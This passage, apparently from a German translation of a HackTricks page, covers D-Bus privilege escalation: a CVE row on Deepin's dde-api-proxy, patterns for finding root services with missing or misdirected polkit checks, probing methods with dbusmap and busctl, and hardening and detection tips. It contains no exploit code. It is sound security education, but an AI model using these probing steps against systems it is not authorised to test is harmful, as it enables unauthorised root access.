| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Ein als Root ausgeführter Kompatibilitätsproxy leitete Anfragen an Backend-Dienste weiter, ohne den Sicherheitskontext des ursprünglichen Aufrufers zu bewahren. Daher vertrauten die Backends dem Proxy als UID 0. | Behandeln Sie D-Bus-Dienste vom Typ **Proxy / Bridge / Kompatibilität** als eigene Fehlerklasse: Wenn sie privilegierte Aufrufe weiterleiten, prüfen Sie, wie die UID und der Polkit-Kontext des Aufrufers an das Backend übermittelt werden. |

Achten Sie auf folgende Muster:
1. Der Dienst wird **als Root auf dem Systembus** ausgeführt.
2. Entweder gibt es **keine Autorisierungsprüfung**, oder die Prüfung erfolgt für das **falsche Subjekt**.
3. Die erreichbare Methode ändert letztlich den Systemzustand: Installation von Paketen, Änderungen an Benutzern oder Gruppen, Bootloader-Konfiguration, Aktualisierung von Geräteprofilen, Schreiben von Dateien oder direkte Befehlsausführung.

Verwenden Sie `dbusmap --enable-probes` oder einen manuellen Aufruf mit `busctl call`, um zu bestätigen, ob eine Methode erreichbar ist. Prüfen Sie anschließend die Richtlinien-XML des Dienstes und die Polkit-Aktionen, um festzustellen, **welches Subjekt** tatsächlich autorisiert wird.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Schnelle Maßnahmen zur Härtung und Erkennung

* Suchen Sie nach für alle beschreibbaren oder für *Senden/Empfangen* offenen Richtlinien:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Verlangen Sie für gefährliche Methoden Polkit – auch *Root* -Proxys sollten die PID des *Aufrufers* an `polkit_authority_check_authorization_sync()` übergeben, nicht ihre eigene.
* Entziehen Sie lang laufenden Hilfsprozessen Privilegien (verwenden Sie `sd_pid_get_owner_uid()`, um nach dem Verbinden mit dem Bus in andere Namespaces zu wechseln).
* Wenn Sie einen Dienst nicht entfernen können, *beschränken* Sie ihn zumindest auf eine dedizierte Unix-Gruppe und schränken Sie den Zugriff in seiner XML-Richtlinie ein.
* Blue-Team: Zeichnen Sie den Systembus mit `busctl capture > /var/log/dbus_$(date +%F).pcapng` auf und importieren Sie die Aufzeichnung zur Anomalieerkennung in Wireshark.

---

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Rechteausweitung über USBCreator-D-Bus unter Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: D-Bus-Dienst ermöglicht die Konfiguration durch beliebige unprivilegierte Benutzer](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Authentifizierungsumgehung im Deepin-D-Bus-Proxy-Dienst (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus – Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap – „Nmap für D-Bus“](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org – D-Bus-Dokumentation](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
